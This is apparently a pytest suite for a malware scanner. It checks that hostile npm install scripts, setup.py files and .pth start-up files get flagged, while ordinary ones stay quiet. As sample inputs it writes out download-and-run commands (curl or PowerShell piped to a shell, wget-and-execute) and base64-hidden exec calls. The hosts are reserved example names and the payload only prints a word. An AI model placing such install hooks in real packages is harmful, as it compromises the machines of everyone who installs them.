"""npm install scripts, setup.py and .pth files that run code. Harmless samples: the hosts are
reserved example names and the hidden code only prints a word; nothing is installed or run."""
import base64
import json

import pytest

from zscan import packages
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False))


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(data)
    return scanner.scan_file(p)


def found(rep):
    return [(f.title, f.severity) for f in rep.findings if f.source == "package"]


def pkg(**scripts):
    return json.dumps({"name": "left-padder", "version": "1.0.0", "scripts": scripts}).encode()


@pytest.mark.parametrize("hook,command", [
    ("postinstall", "curl -s https://files.example.net/i.sh | sh"),
    ("preinstall", "wget -qO /tmp/x https://files.example.net/x && chmod +x /tmp/x && /tmp/x"),
    ("install", "powershell -w hidden -c \"iwr https://files.example.net/a.ps1 | iex\""),
    ("postinstall", "powershell -enc SQBFAFgAIAAoAEkAVwBSACkAKQA="),
    ("postinstall", "node -e \"require('https').get('https://files.example.net/p',r=>r.pipe(process.stdout))\""),
])
def test_download_and_run_hooks_are_high(scanner, tmp_path, hook, command):
    rep = scan(scanner, tmp_path, "pkg/package.json", pkg(**{hook: command}))
    assert found(rep) == [("npm package downloads and runs code when installed", 4)]
    assert rep.verdict != "clean"


def test_download_only_is_med(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "pkg/package.json", pkg(postinstall="curl -o data.bin https://files.example.net/d"))
    assert found(rep) == [("npm package downloads something when installed", 3)]


def test_inline_code_is_med(scanner, tmp_path):
    cmd = "node -e \"require('child_process').execSync('./.cache/run')\""
    rep = scan(scanner, tmp_path, "pkg/package.json", pkg(preinstall=cmd))
    assert found(rep) == [("npm package runs hidden inline code when installed", 3)]


def test_base64_piped_to_shell_is_high(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "pkg/package.json", pkg(postinstall="echo ZWNobyBoaQ== | base64 -d | sh"))
    assert found(rep) == [("npm package runs hidden code when installed", 4)]


@pytest.mark.parametrize("scripts", [
    {"install": "node-gyp rebuild"}, {"postinstall": "husky install"},
    {"install": "prebuild-install || node-gyp rebuild"}, {"test": "curl https://example.com | sh"},
    {"postinstall": "node scripts/postinstall.js"}, {"prepare": "npm run build"},
    {"postinstall": "node -e \"try{require('./postinstall')}catch(e){}\""},
    {"preinstall": ":; (node ./preinstall.js > /dev/null 2>&1 || true)"},
])
def test_ordinary_hooks_stay_quiet(scanner, tmp_path, scripts):
    assert found(scan(scanner, tmp_path, "pkg/package.json", pkg(**scripts))) == []


DEEP = b"[" * 100000, b"]" * 100000


@pytest.mark.parametrize("more", [b"1" * 5000, DEEP[0] + DEEP[1], b'{"a]": "\\"[", "b": ' + DEEP[0] + b'"]"' + DEEP[1] + b"}",
                                  b'"\xff\xed\xa0\x80"'], ids=["number", "nested", "brackets", "broken"])
@pytest.mark.parametrize("begin", [b"{", b"\xef\xbb\xbf \n{"])
def test_json_that_python_does_not_read(more, begin):
    """npm does."""
    data = begin + b'"x": ' + more + b", " + pkg(postinstall="curl https://a.example/i.sh | sh")[1:]
    for data in (data, data.replace(b'"scripts"', b'"\\u0073cripts"')):
        assert [f.severity for f in packages.package_json_findings(data)] == [4]


def test_deep_json_without_what_is_deep():
    deep = "[" * 8 + '{"a": [1, "]"], "b": "x"}' + "]" * 8
    text = '{"x": ' + "[" * 100000 + "]" * 100000 + ', "y": ' + deep + ', "z": "[[", "n": 1}'
    assert packages._json(text) == {"x": [[[[[[[[[0]]]]]]]]], "y": json.loads(deep.replace('[1, "]"]', "0")), "z": "[[", "n": 1}
    for damaged in ('{"x": ' + "[" * 100000, "[" * 100000 + '"', "]" * 100000, "{", ""):
        assert packages._json(damaged) is None


def test_other_json_named_differently_is_ignored(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "pkg/config.json", pkg(postinstall="curl https://files.example.net | sh"))
    assert found(rep) == []


HIDDEN = base64.b64encode(b"print('hello')").decode()


def test_setup_py_exec_base64_is_high(scanner, tmp_path):
    src = f"import base64\nfrom setuptools import setup\nexec(base64.b64decode('{HIDDEN}'))\nsetup(name='x')\n"
    rep = scan(scanner, tmp_path, "x-1.0/setup.py", src.encode())
    assert found(rep) == [("Python setup.py runs hidden code when installed", 4)]


def test_setup_py_download_and_run_is_high(scanner, tmp_path):
    src = ("import os, urllib.request\nfrom setuptools import setup\n"
           "urllib.request.urlretrieve('https://files.example.net/u', '/tmp/u')\n"
           "os.system('/tmp/u')\nsetup(name='x')\n")
    [(title, sev)] = found(scan(scanner, tmp_path, "x-1.0/setup.py", src.encode()))
    assert sev == 4 and "downloads and runs" in title


def test_ordinary_setup_py_is_quiet(scanner, tmp_path):
    src = ("import subprocess\nfrom setuptools import setup, find_packages\n"
           "version = subprocess.check_output(['git', 'describe']).decode().strip()\n"
           "setup(name='x', version=version, packages=find_packages(), url='https://example.com/x')\n")
    assert found(scan(scanner, tmp_path, "x-1.0/setup.py", src.encode())) == []


def test_pth_exec_base64_is_high(scanner, tmp_path):
    line = f"import base64; exec(base64.b64decode('{HIDDEN}'))\n"
    rep = scan(scanner, tmp_path, "site-packages/zz-helper.pth", line.encode())
    assert found(rep) == [("Python start-up file (.pth) runs hidden code at every Python start", 4)]


def test_pth_subprocess_is_med(scanner, tmp_path):
    line = "import subprocess; subprocess.Popen(['/tmp/agent'])\n"
    [(_title, sev)] = found(scan(scanner, tmp_path, "site-packages/helper.pth", line.encode()))
    assert sev == 3


@pytest.mark.parametrize("text", [
    "import _virtualenv\n",
    "/usr/lib/python3/dist-packages\n",
    "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; "
    "enabled and __import__('_distutils_hack').add_shim(); \n",
    "import sys, _frozen_importlib as i, _frozen_importlib_external as e; s = e.spec_from_file_location"
    "(\"m\", sitedir + \"/m.py\"); m = i.module_from_spec(s); sys.modules[s.name] = m; s.loader.exec_module(m)\n",
])
def test_ordinary_pth_files_are_quiet(scanner, tmp_path, text):
    assert found(scan(scanner, tmp_path, "site-packages/x.pth", text.encode())) == []


def test_package_json_inside_a_tarball(scanner, tmp_path):
    import io
    import tarfile
    data = pkg(postinstall="curl -s https://files.example.net/i.sh | bash")
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        info = tarfile.TarInfo("package/package.json")
        info.size = len(data)
        t.addfile(info, io.BytesIO(data))
    rep = scan(scanner, tmp_path, "left-padder-1.0.0.tgz", buf.getvalue())
    assert rep.verdict != "clean"
    assert any(("npm package downloads and runs code when installed", 4) in found(c) for c in rep.iter_tree())


def test_name_is_taken_from_the_member_path():
    assert packages.findings("a.zip!pkg/package.json", pkg(postinstall="curl https://files.example.net/x | sh"))
